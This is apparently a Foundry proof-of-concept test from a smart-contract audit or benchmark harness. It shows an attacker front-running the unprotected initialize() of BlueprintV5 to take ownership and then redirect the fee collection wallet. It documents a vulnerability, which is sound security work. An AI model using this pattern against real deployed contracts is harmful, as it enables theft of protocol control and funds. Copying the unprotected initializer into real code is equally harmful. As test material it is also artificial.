// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import {BlueprintV5} from "../src/BlueprintV5.sol";

contract Exploit_199_L09b1_r4 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xBEEF);
        _attacker(attacker);
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // Fresh upgradeable deployment (as would exist behind a proxy for V5/V6).
        // initialize() has no onlyOwner / initializer-sender restriction, so an
        // unprivileged attacker front-runs the admin's initialization call and
        // claims ownership of the protocol.
        BlueprintV5 bp = new BlueprintV5();

        vm.prank(attacker);
        bp.initialize();

        assertEq(bp.owner(), attacker, "attacker did not become owner");

        // Confirm attacker now controls admin functions
        vm.prank(attacker);
        bp.setFeeCollectionWalletAddress(address(0x1234));
        assertEq(bp.feeCollectionWalletAddress(), address(0x1234), "onlyOwner call failed");
    }
}
